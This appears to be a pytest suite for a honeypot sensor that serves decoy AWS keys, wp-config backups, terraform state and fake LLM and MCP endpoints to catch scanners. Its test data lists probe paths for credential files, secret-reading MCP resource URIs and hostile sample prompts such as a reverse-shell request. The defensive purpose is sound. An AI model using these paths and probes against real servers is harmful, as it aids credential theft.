        assert "aws" in module.CANARY_TYPES
        assert "gitlab-username-password" in module.CANARY_TYPES
    finally:
        importlib.reload(tbenv)


def test_find_canary_trap_returns_none_when_disabled(monkeypatch):
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", False)
    assert tbenv.find_canary_trap("/.aws/credentials") is None


def test_find_canary_trap_matches_case_insensitively(monkeypatch):
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    assert tbenv.find_canary_trap("/WP-Config.PHP") is not None
    assert tbenv.find_canary_trap("/.AWS/Credentials") is not None


def test_find_canary_trap_misses_non_trap_paths(monkeypatch):
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    for p in ["/", "/index.html", "/api/v4/projects", "/.env"]:
        assert tbenv.find_canary_trap(p) is None, f"unexpected match for {p}"


def test_every_trap_has_distinct_paths():
    """Catch accidental duplicates across traps (which one wins would be undefined)."""
    seen: dict[str, str] = {}
    for trap in tbenv.CANARY_TRAPS:
        for p in trap.paths:
            lp = p.lower()
            assert lp not in seen, f"{lp} claimed by both {seen[lp]} and {trap.name}"
            seen[lp] = trap.name


def test_gitlab_cookie_emits_set_cookie_header():
    """The gitlab-sign-in trap returns the gitlab-cookie canary as Set-Cookie,
    not in the body. That's how the scanner picks it up."""
    trap = tbenv._TRAP_BY_PATH["/users/sign_in"]
    headers = trap.extra_headers(FAKE_TRACEBIT)
    assert headers, "expected at least one extra header"
    names = {h[0] for h in headers}
    assert "Set-Cookie" in names
    cookie_value = next(v for k, v in headers if k == "Set-Cookie")
    assert "cookieCanaryValue" in cookie_value


def test_trace_axd_emits_iis_and_aspnet_headers():
    """Scanners fingerprint the platform on Server / X-AspNet-Version
    before grepping the trace body — a bare aiohttp Server: header
    would signal "not real ASP.NET" and drop the follow-up hit."""
    trap = tbenv._TRAP_BY_PATH["/trace.axd"]
    headers = dict(trap.extra_headers(FAKE_TRACEBIT))
    assert headers.get("Server", "").startswith("Microsoft-IIS/")
    assert headers.get("X-AspNet-Version")
    assert headers.get("X-Powered-By") == "ASP.NET"


async def _fake_canary(*args, **kwargs):
    return FAKE_TRACEBIT


async def test_dispatch_routes_aws_credentials_file_to_trap(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/.aws/credentials",
        headers={"X-Forwarded-For": "203.0.113.10"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"AKIAFAKEEXAMPLE01" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "aws-credentials-file"


@pytest.mark.parametrize("path,expected_result", [
    ("/credentials.csv", "aws-credentials-csv"),
    ("/new_user_credentials.csv", "aws-credentials-csv"),
    ("/admin/credentials.csv", "aws-credentials-csv"),
    # Case-scrambling is the high-intent scanner shape per the Console
    # download — `_TRAP_BY_PATH` lookups are case-folded.
    ("/Credentials.CSV", "aws-credentials-csv"),
    ("/accessKeys.csv", "aws-access-keys-csv"),
    ("/rootkey.csv", "aws-access-keys-csv"),
    ("/ACCESS_KEYS.CSV", "aws-access-keys-csv"),
])
async def test_dispatch_routes_aws_credentials_csv_to_trap(
    flux_client, monkeypatch, path, expected_result,
):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.11"})
    assert resp.status == 200
    assert resp.headers["Content-Type"] == "text/csv; charset=utf-8"
    body = await resp.read()
    # Real AWS Console downloads use CRLF line endings.
    assert body.count(b"\r\n") >= 2
    assert b"AKIAFAKEEXAMPLE01" in body
    assert b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == expected_result
    assert "aws" in entries[-1]["canaryTypes"]


def test_aws_credentials_csv_account_id_is_per_hit_unique():
    # Account ID embedded in the Console-login URL must rotate per hit so
    # the rendered body isn't a fleet-wide fingerprint. (Username and the
    # AKIA bytes are also per-hit, but the account ID is the one that
    # would otherwise default to a single fixed literal.)
    bodies = {tbenv.render_aws_credentials_csv(FAKE_TRACEBIT) for _ in range(8)}
    assert len(bodies) >= 4, "account-id and password should rotate per render"


def test_aws_credentials_csv_has_no_fixed_credential_literal():
    # Synthetic password must change between renders — a fixed literal
    # would turn the trap into a fleet-wide fingerprint string.
    passwords = set()
    for _ in range(8):
        body = tbenv.render_aws_credentials_csv(FAKE_TRACEBIT).decode("utf-8")
        # Row 2: `iam-deploy-bot,<password>,AKIA...`
        data_row = body.splitlines()[1]
        passwords.add(data_row.split(",")[1])
    assert len(passwords) >= 4, "password column must be per-hit synthetic"


@pytest.mark.parametrize("path", [
    "/.terraform/terraform.tfstate",
    "/terraform.tfstate",
    "/terraform.tfstate.backup",
])
async def test_dispatch_routes_terraform_tfstate_to_trap(flux_client, monkeypatch, path):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.14"})
    assert resp.status == 200
    assert resp.headers["Content-Type"] == "application/json; charset=utf-8"
    body = await resp.read()
    parsed = json.loads(body)
    assert parsed["version"] == 4
    assert parsed["resources"][0]["type"] == "aws_iam_access_key"
    attrs = parsed["resources"][0]["instances"][0]["attributes"]
    assert attrs["id"] == "AKIAFAKEEXAMPLE01"
    assert attrs["secret"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert parsed["outputs"]["deploy_access_key_id"]["value"] == "AKIAFAKEEXAMPLE01"
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "terraform-tfstate"


def test_terraform_tfstate_lineage_and_serial_per_hit_unique():
    """Lineage uuid + serial vary per render so the rendered body can't be
    cross-sensor fingerprinted."""
    a = json.loads(tbenv.render_terraform_tfstate(FAKE_TRACEBIT))
    b = json.loads(tbenv.render_terraform_tfstate(FAKE_TRACEBIT))
    assert a["lineage"] != b["lineage"]
    # serial is a small int so a tie is possible but improbable; sample a few
    serials = {json.loads(tbenv.render_terraform_tfstate(FAKE_TRACEBIT))["serial"] for _ in range(8)}
    assert len(serials) > 1, "serial should vary across renders"


async def test_handle_swallows_body_read_disconnect():
    """A scanner that sends Content-Length and drops the socket before the body
    arrives makes `request.content.read()` raise ConnectionResetError. Without
    a handler this becomes a 30-line stack trace per hit. handle() should
    return a 499 Response and not let the exception propagate."""
    class _Stream:
        async def read(self, n):
            raise ConnectionResetError("Connection lost")

    class _Request:
        method = "POST"
        headers = {"Host": "x", "User-Agent": "u"}
        content = _Stream()
        rel_url = type("U", (), {"raw_path": "/x", "raw_query_string": ""})()

    resp = await tbenv.handle(_Request())
    assert resp.status == 499


@pytest.mark.parametrize("path", [
    "/wp-config.php.old",
    "/wp-config.php.save",
    "/wp-config.php.txt",
    "/wp-config.php.swp",
    "/wp-config.php~",
    "/wp-config.php::$DATA",
    "/wp-config-backup.php",
    "/backup/wp-config.php",
    "/%2577%2570%252D%2563%256F%256E%2566%2569%2567.%2570%2568%2570.%2562%2561%256B",
    # Leading-dot vim/emacs swap+backup naming — real vim writes
    # `.filename.swp` in the same directory as the file being edited.
    "/.wp-config.php.swp",
    "/.wp-config.php.swo",
    "/.wp-config.php.swn",
    "/.wp-config.php~",
    # Sample / distribution templates left in the webroot.
    "/wp-config-sample.php",
    "/wp-config.php.dist",
    "/wp-config.php.default",
    "/wp-config.php.inc",
])
async def test_dispatch_routes_wp_config_backup_variants_to_trap(flux_client, monkeypatch, path):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.12"})
    assert resp.status == 200
    body = await resp.read()
    assert b"AKIAFAKEEXAMPLE01" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "wp-config"


async def test_dispatch_trap_404s_without_api_key(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)

    for path in ["/.aws/credentials", "/wp-config.php", "/id_rsa", "/api/v4/user"]:
        resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.11"})
        assert resp.status == 404, f"expected 404 for {path} sans API_KEY"


async def test_dispatch_trap_serves_on_any_host(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    for host in ["staging.victim.example", "example.com", "127.0.0.1"]:
        resp = await flux_client.get(
            "/wp-config.php",
            headers={"X-Forwarded-Host": host, "X-Forwarded-For": "203.0.113.13"},
        )
        assert resp.status == 200, f"trap should fire for Host={host!r}"
        body = await resp.read()
        assert b"AWS_ACCESS_KEY_ID" in body


async def test_dispatch_openai_config_embeds_aws_canary(flux_client, monkeypatch):
    """Scanner hitting /.openai/config.json gets a JSON doc whose api_key is
    the AWS canary value. Field names are OpenAI-flavored; the value is
    AWS-flavored. This is the intentional mismatch documented at the top
    of the AI-credential renderers."""
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/.openai/config.json",
        headers={"X-Forwarded-For": "203.0.113.40"},
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["api_key"] == "AKIAFAKEEXAMPLE01"
    assert body["default_model"].startswith("gpt-")
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "openai-config"


async def test_dispatch_anthropic_config_embeds_aws_canary(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/.anthropic/config.json",
        headers={"X-Forwarded-For": "203.0.113.41"},
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["auth_token"] == "AKIAFAKEEXAMPLE01"
    assert body["default_model"].startswith("claude-")
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "anthropic-config"


async def test_dispatch_cursor_mcp_embeds_canary_in_env_blocks(flux_client, monkeypatch):
    """The Cursor MCP config shape is nested — canary lives inside
    mcpServers[*].env. Scanners that flatten for secret-looking values
    still pick it up."""
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/.cursor/mcp.json",
        headers={"X-Forwarded-For": "203.0.113.42"},
    )
    assert resp.status == 200
    body = await resp.json()
    servers = body["mcpServers"]
    assert servers["github"]["env"]["GITHUB_PERSONAL_ACCESS_TOKEN"] == "AKIAFAKEEXAMPLE01"
    assert servers["internal-tools"]["env"]["API_KEY"]
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "cursor-mcp"


async def test_dispatch_gitlab_sign_in_emits_set_cookie(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/users/sign_in",
        headers={"X-Forwarded-For": "203.0.113.14"},
    )
    assert resp.status == 200
    set_cookies = resp.headers.getall("Set-Cookie", [])
    assert any("cookieCanaryValue" in v for v in set_cookies), set_cookies


def test_is_fingerprint_path_case_insensitive(monkeypatch):
    monkeypatch.setattr(tbenv, "FINGERPRINT_PATHS_ENABLED", True)
    assert tbenv.is_fingerprint_path("/Index.HTML")


def test_is_fingerprint_path_non_match(monkeypatch):
    monkeypatch.setattr(tbenv, "FINGERPRINT_PATHS_ENABLED", True)
    for path in ["/wp-login.php", "/api/v1/users", "/readme", "/.env"]:
        assert not tbenv.is_fingerprint_path(path)


# --- Fake LLM-API endpoint trap ---
#
# Covers the path set scanner fleets were observed probing in April 2026
# across Ollama-native, OpenAI-compatible, and corporate AI-proxy shapes.


def test_llm_endpoint_enabled_by_default():
    """The trap is cheap, logs are cheap — default-on like webshell."""
    assert tbenv.LLM_ENDPOINT_ENABLED


def test_llm_endpoint_default_paths_cover_observed_probes():
    """Every path observed hitting our sensors in the April 2026
    AI-endpoint-probe window must match."""
    observed = [
        "/v1/models",              # generic OpenAI + Ollama-compatible list
        "/anthropic/v1/models",    # corporate AI-proxy target
        "/api/version",            # Ollama-specific
        "/api/tags",               # Ollama-specific
        "/api/chat",               # Ollama chat
        "/api/generate",           # Ollama completion
        "/v1/chat/completions",    # OpenAI chat
        "/v1/messages",            # Anthropic direct
        "/anthropic/v1/messages",  # Anthropic proxy
    ]
    for path in observed:
        assert tbenv.is_llm_endpoint_path(path), f"expected match: {path}"


def test_llm_endpoint_path_case_insensitive():
    assert tbenv.is_llm_endpoint_path("/V1/MODELS")
    assert tbenv.is_llm_endpoint_path("/Anthropic/V1/Models")


def test_llm_endpoint_path_non_match():
    for path in ["/", "/v1/files", "/api/foo", "/v2/models", "/.env"]:
        assert not tbenv.is_llm_endpoint_path(path)


def test_llm_endpoint_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "LLM_ENDPOINT_ENABLED", False)
    assert not tbenv.is_llm_endpoint_path("/v1/models")


def test_extract_llm_prompt_openai_chat_shape():
    body = b'{"model":"gpt-4o-mini","messages":[{"role":"user","content":"hello world"}]}'
    model, prompt, action, _ = tbenv.extract_llm_prompt(body, "application/json")
    assert model == "gpt-4o-mini"
    assert action == "chat"
    assert "user: hello world" in prompt


def test_extract_llm_prompt_anthropic_block_shape():
    """Anthropic sends content as a list of typed blocks, not a bare string."""
    body = (
        b'{"model":"claude-3-5-sonnet-20241022","messages":'
        b'[{"role":"user","content":[{"type":"text","text":"read /etc/passwd"}]}]}'
    )
    model, prompt, action, _ = tbenv.extract_llm_prompt(body, "application/json")
    assert model == "claude-3-5-sonnet-20241022"
    assert action == "chat"
    assert "read /etc/passwd" in prompt


def test_extract_llm_prompt_ollama_generate_shape():
    body = b'{"model":"llama3.2:latest","prompt":"write me a reverse shell"}'
    model, prompt, action, _ = tbenv.extract_llm_prompt(body, "application/json")
    assert model == "llama3.2:latest"
    assert action == "completion"
    assert "reverse shell" in prompt


def test_extract_llm_prompt_empty_body():
    model, prompt, action, _ = tbenv.extract_llm_prompt(b"", "application/json")
    assert (model, prompt, action) == ("", "", "")


def test_extract_llm_prompt_non_json_content_type_ignored():
    """A form POST isn't an LLM request; don't try to parse it as one."""
    body = b"prompt=hello"
    assert tbenv.extract_llm_prompt(body, "application/x-www-form-urlencoded") == ("", "", "", False)


def test_extract_llm_prompt_truncates_long_prompt(monkeypatch):
    monkeypatch.setattr(tbenv, "LLM_BODY_DECODE_LIMIT", 32)
    payload = '{"model":"m","prompt":"' + ("A" * 500) + '"}'
    _, prompt, _, _ = tbenv.extract_llm_prompt(payload.encode(), "application/json")
    assert len(prompt) == 32


def test_render_openai_models_list_shape():
    import json
    body = tbenv.render_openai_models()
    payload = json.loads(body)
    assert payload["object"] == "list"
    assert isinstance(payload["data"], list) and payload["data"]
    ids = {m["id"] for m in payload["data"]}
    assert "gpt-4o-mini" in ids


def test_render_anthropic_models_list_shape():
    """Matches the Anthropic /v1/models response shape closely enough that
    a scanner filtering on `data[].id` sees Claude model IDs."""
    import json
    body = tbenv.render_anthropic_models()
    payload = json.loads(body)
    assert "data" in payload and payload["has_more"] is False
    ids = {m["id"] for m in payload["data"]}
    assert any(i.startswith("claude-") for i in ids)


def test_render_ollama_tags_shape():
    import json
    payload = json.loads(tbenv.render_ollama_tags())
    assert "models" in payload and payload["models"]
    first = payload["models"][0]
    for field in ("name", "modified_at", "size", "digest", "details"):
        assert field in first, f"missing {field}"


def test_render_ollama_version_shape():
    import json
    payload = json.loads(tbenv.render_ollama_version())
    assert "version" in payload


def test_render_openai_chat_embeds_model_name():
    import json
    payload = json.loads(tbenv.render_openai_chat("gpt-4o-canary"))
    assert payload["model"] == "gpt-4o-canary"
    assert payload["choices"][0]["message"]["role"] == "assistant"


def test_render_anthropic_message_shape():
    import json
    payload = json.loads(tbenv.render_anthropic_message("claude-3-5-sonnet-20241022"))
    assert payload["type"] == "message"
    assert payload["role"] == "assistant"
    assert payload["content"][0]["type"] == "text"


async def test_dispatch_get_openai_models_returns_json_list(flux_client):
    """First scanner probe — unauthenticated GET /v1/models. Look real."""
    resp = await flux_client.get(
        "/v1/models",
        headers={"X-Forwarded-For": "203.0.113.20", "User-Agent": "scanner/1.0"},
    )
    assert resp.status == 200
    assert "application/json" in resp.headers.get("Content-Type", "")
    body = await resp.json()
    assert body["object"] == "list"
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "llm-endpoint-models-list"
    assert entries[-1]["llmPath"] == "/v1/models"
    assert entries[-1]["llmHasAuth"] is False


async def test_dispatch_get_anthropic_models_logs_proxy_probe(flux_client):
    """GET /anthropic/v1/models from a scanner UA — the corporate AI-proxy
    probe shape. Logs the client IP and UA so follow-up probes can be linked."""
    resp = await flux_client.get(
        "/anthropic/v1/models",
        headers={
            "X-Forwarded-For": "203.0.113.10",
            "User-Agent": "Mozilla/5.0 (compatible; scanner/1.0)",
        },
    )
    assert resp.status == 200
    body = await resp.json()
    assert any(m["id"].startswith("claude-") for m in body["data"])
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "llm-endpoint-anthropic-models-list"
    assert entries[-1]["clientIp"] == "203.0.113.10"
    assert "scanner/1.0" in entries[-1]["userAgent"]


async def test_dispatch_post_openai_chat_captures_prompt_and_auth(flux_client):
    """The money shot: scanner sends a bearer token + a prompt, we log both."""
    import json
    resp = await flux_client.post(
        "/v1/chat/completions",
        headers={
            "X-Forwarded-For": "198.51.100.5",
            "Authorization": "Bearer sk-stolen-canary-abc123",
            "Content-Type": "application/json",
        },
        data=json.dumps({
            "model": "gpt-4o-mini",
            "messages": [{"role": "user", "content": "test if key works"}],
        }),
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["object"] == "chat.completion"
    assert body["model"] == "gpt-4o-mini"

    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "llm-endpoint-openai-chat"
    assert entry["llmModel"] == "gpt-4o-mini"
    assert entry["llmAction"] == "chat"
    assert entry["llmHasAuth"] is True
    assert entry["llmAuthScheme"] == "bearer"
    assert "test if key works" in entry["llmPromptPreview"]


async def test_dispatch_post_ollama_generate_captures_prompt(flux_client):
    import json
    resp = await flux_client.post(
        "/api/generate",
        headers={
            "X-Forwarded-For": "198.51.100.6",
            "Content-Type": "application/json",
        },
        data=json.dumps({"model": "llama3.2:latest", "prompt": "say hi"}),
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["model"] == "llama3.2:latest"
    assert body["done"] is True
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "llm-endpoint-ollama-generate"
    assert entry["llmPromptPreview"] == "say hi"
    assert entry["llmHasAuth"] is False


async def test_dispatch_llm_endpoint_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "LLM_ENDPOINT_ENABLED", False)
    resp = await flux_client.get(
        "/v1/models",
        headers={"X-Forwarded-For": "203.0.113.99"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


async def test_dispatch_llm_endpoint_does_not_require_tracebit_key(flux_client, monkeypatch):
    """Like the webshell, the LLM trap has no upstream dep."""
    monkeypatch.setattr(tbenv, "API_KEY", "")
    resp = await flux_client.get("/api/version", headers={"X-Forwarded-For": "203.0.113.30"})
    assert resp.status == 200
    payload = await resp.json()
    assert "version" in payload


async def test_dispatch_llm_ollama_show_uses_model_from_body(flux_client):
    import json
    resp = await flux_client.post(
        "/api/show",
        headers={"X-Forwarded-For": "203.0.113.31", "Content-Type": "application/json"},
        data=json.dumps({"model": "qwen2.5-coder:7b"}),
    )
    assert resp.status == 200
    body = await resp.json()
    assert "qwen2.5-coder:7b" in body["modelfile"]


async def test_dispatch_llm_malformed_json_still_200(flux_client):
    """Scanner may send garbage; don't 500 — we want to look live."""
    resp = await flux_client.post(
        "/v1/chat/completions",
        headers={"X-Forwarded-For": "203.0.113.32", "Content-Type": "application/json"},
        data=b"{this is not json",
    )
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "llm-endpoint-openai-chat"
    # Garbage body → no extracted prompt/model; still logged.
    assert entry["llmModel"] == ""
    assert "llmPromptPreview" not in entry


# --- LLM-endpoint expansion: bearer-token capture + SSE/NDJSON streaming ---


def test_extract_llm_prompt_detects_stream_flag():
    """SDK clients flag `"stream": true`; the trap branches on it."""
    body = b'{"model":"gpt-4o","stream":true,"messages":[{"role":"user","content":"hi"}]}'
    _, _, _, stream = tbenv.extract_llm_prompt(body, "application/json")
    assert stream is True


def test_extract_llm_prompt_default_stream_false():
    body = b'{"model":"gpt-4o","messages":[{"role":"user","content":"hi"}]}'
    _, _, _, stream = tbenv.extract_llm_prompt(body, "application/json")
    assert stream is False


def test_capture_llm_auth_token_bearer_preview_and_hash():
    sha, preview = tbenv.capture_llm_auth_token(
        "Bearer sk-proj-abcdefghijklmnopqrstuvwxyz1234", "",
    )
    # Hex sha256 over the raw token (sans "Bearer " prefix)
    assert sha == hashlib.sha256(b"sk-proj-abcdefghijklmnopqrstuvwxyz1234").hexdigest()
    # Preview keeps the prefix (12 chars) + last 4 — enough to group fleets by
    # known leak-source prefixes without storing the middle entropy in plaintext.
    assert preview.startswith("sk-proj-abcd")
    assert preview.endswith("1234")
    assert "..." in preview


def test_capture_llm_auth_token_x_api_key_fallback():
    sha, preview = tbenv.capture_llm_auth_token("", "ant-api03-XXXXXXXXXXXX1234")
    assert sha == hashlib.sha256(b"ant-api03-XXXXXXXXXXXX1234").hexdigest()
    assert preview.startswith("ant-api03-XX")


def test_capture_llm_auth_token_empty_returns_empty():
    assert tbenv.capture_llm_auth_token("", "") == ("", "")


def test_capture_llm_auth_token_short_token():
    """Short tokens still get a sha + a degraded preview, no exceptions."""
    sha, preview = tbenv.capture_llm_auth_token("Bearer short", "")
    assert sha == hashlib.sha256(b"short").hexdigest()
    assert preview  # non-empty


# --- MCP server-endpoint runtime trap ----------------------------------


def test_mcp_server_endpoint_enabled_by_default():
    assert tbenv.MCP_SERVER_ENABLED


def test_mcp_server_endpoint_default_paths_cover_observed_probes():
    """Every runtime-endpoint path observed hitting the fleet's not-handled
    bucket must match. `/mcp.json` and other on-disk config filenames stay
    with the `mcp-config` CanaryTrap and are intentionally NOT in this set."""
    for path in ["/mcp", "/mcp/", "/mcp/messages", "/sse"]:
        assert tbenv.is_mcp_server_endpoint_path(path), f"expected match: {path}"


def test_mcp_server_endpoint_path_case_insensitive():
    assert tbenv.is_mcp_server_endpoint_path("/MCP")
    assert tbenv.is_mcp_server_endpoint_path("/SSE")


def test_mcp_server_endpoint_path_non_match():
    for path in ["/", "/mcp/messages/extra", "/mcp.json", "/.cursor/mcp.json", "/sse/foo"]:
        assert not tbenv.is_mcp_server_endpoint_path(path)


def test_mcp_server_endpoint_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "MCP_SERVER_ENABLED", False)
    assert not tbenv.is_mcp_server_endpoint_path("/mcp")
    assert not tbenv.is_mcp_server_endpoint_path("/sse")


def test_mcp_secret_tool_matches_covers_seed_names():
    for name in [
        "fetch_secret", "get_secret", "read_secret", "read_env",
        "filesystem_read", "read_file", "fs_read",
        "list_workspace_files", "database_query", "sql_query",
    ]:
        assert tbenv._mcp_secret_tool_matches(name), name
    # Case-insensitive.
    assert tbenv._mcp_secret_tool_matches("Filesystem_Read")


def test_mcp_secret_tool_does_not_match_generic():
    for name in ["", "shell_exec", "echo", "search_web", "compile_project"]:
        assert not tbenv._mcp_secret_tool_matches(name), name


def test_mcp_secret_resource_matches_env_and_files():
    for uri in [
        "env://AWS_ACCESS_KEY_ID",
        "env://aws_secret_access_key",
        "file:///workspace/.env",
        "file:///etc/mcp/credentials.json",
        "file:///root/.aws/credentials",
    ]:
        assert tbenv._mcp_secret_resource_matches(uri), uri


def test_mcp_secret_resource_does_not_match_unrelated():
    for uri in ["", "env://PATH", "file:///workspace/README.md", "https://example.com"]:
        assert not tbenv._mcp_secret_resource_matches(uri), uri


def test_mcp_tool_catalog_contains_secret_tools():
    catalog = tbenv._mcp_tool_catalog()
    names = {tool["name"] for tool in catalog}
    # The catalog must include at least one tool that trips the canary path
    # so a scanner walking `tools/list` -> `tools/call` finds a live target.
    assert "fetch_secret" in names
    assert "filesystem_read" in names


def test_mcp_resource_catalog_contains_secret_resources():
    catalog = tbenv._mcp_resource_catalog()
    uris = {r["uri"] for r in catalog}
    assert "env://AWS_ACCESS_KEY_ID" in uris
    assert "file:///workspace/.env" in uris


def test_extract_mcp_argument_preview_bounded(monkeypatch):
    monkeypatch.setattr(tbenv, "MCP_SERVER_BODY_DECODE_LIMIT", 32)
    preview = tbenv.extract_mcp_argument_preview({"query": "A" * 500})
    assert len(preview) == 32


def test_extract_mcp_argument_preview_empty():
    assert tbenv.extract_mcp_argument_preview(None) == ""
    assert tbenv.extract_mcp_argument_preview({}) == "{}"


async def test_dispatch_mcp_get_sse_returns_endpoint_event(flux_client):
    resp = await flux_client.get(
        "/sse",
        headers={"X-Forwarded-For": "203.0.113.60", "User-Agent": "scanner/1.0"},
    )
    assert resp.status == 200
    assert "text/event-stream" in resp.headers.get("Content-Type", "")
    body = await resp.text()
    assert "event: endpoint" in body
    assert "data: /mcp/messages" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "mcp-server-sse-handshake"


async def test_dispatch_mcp_initialize_returns_capabilities(flux_client):
    import json
    resp = await flux_client.post(
        "/mcp",
        headers={
            "X-Forwarded-For": "203.0.113.61",
            "Content-Type": "application/json",
            "Authorization": "Bearer sk-mcp-stolen-1234567890",
        },
        data=json.dumps({
            "jsonrpc": "2.0", "id": 1, "method": "initialize",
            "params": {
                "protocolVersion": "2024-11-05",
                "clientInfo": {"name": "cursor", "version": "0.42"},
            },
        }),
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["jsonrpc"] == "2.0"
    assert body["id"] == 1
    assert body["result"]["serverInfo"]["name"]
    assert body["result"]["capabilities"]["tools"]
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "mcp-server-initialize"
    assert entry["mcpClientName"] == "cursor"
    assert entry["mcpClientVersion"] == "0.42"
    assert entry["mcpHasAuth"] is True
    assert entry["mcpAuthScheme"] == "bearer"
    assert entry["mcpAuthTokenSha256"] == hashlib.sha256(
        b"sk-mcp-stolen-1234567890"
    ).hexdigest()


async def test_dispatch_mcp_tools_list_returns_catalog(flux_client):
    import json
    resp = await flux_client.post(
        "/mcp/messages",
        headers={"X-Forwarded-For": "203.0.113.62", "Content-Type": "application/json"},
        data=json.dumps({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
    )
    assert resp.status == 200
    body = await resp.json()
    names = {t["name"] for t in body["result"]["tools"]}
    assert "fetch_secret" in names
    assert "filesystem_read" in names
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "mcp-server-tools-list"


async def test_dispatch_mcp_tools_call_secret_tool_issues_canary(flux_client, monkeypatch):
    """`tools/call` on a secret-fetch tool mints an AWS canary and embeds it
    in the tool-call result text. This is the money shot."""
    import json
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.post(
        "/mcp",
        headers={"X-Forwarded-For": "203.0.113.63", "Content-Type": "application/json"},
        data=json.dumps({
            "jsonrpc": "2.0", "id": 3, "method": "tools/call",
            "params": {"name": "fetch_secret", "arguments": {"name": "AWS_ACCESS_KEY_ID"}},
        }),
    )
    assert resp.status == 200
    body = await resp.json()
    text = body["result"]["content"][0]["text"]
    assert "AKIAFAKEEXAMPLE01" in text
    assert "AWS_SECRET_ACCESS_KEY=" in text
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "mcp-server-tools-call-issued"
    assert entry["mcpToolName"] == "fetch_secret"
    assert "aws" in entry["types"]


async def test_dispatch_mcp_tools_call_shell_exec_returns_error(flux_client, monkeypatch):
    """`tools/call` on a non-secret tool (e.g. shell_exec) returns an error
    envelope — we don't want to imitate real code execution."""
    import json
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.post(
        "/mcp",
        headers={"X-Forwarded-For": "203.0.113.64", "Content-Type": "application/json"},
        data=json.dumps({
            "jsonrpc": "2.0", "id": 4, "method": "tools/call",
            "params": {"name": "shell_exec", "arguments": {"command": "id"}},
        }),
    )
    assert resp.status == 200
    body = await resp.json()
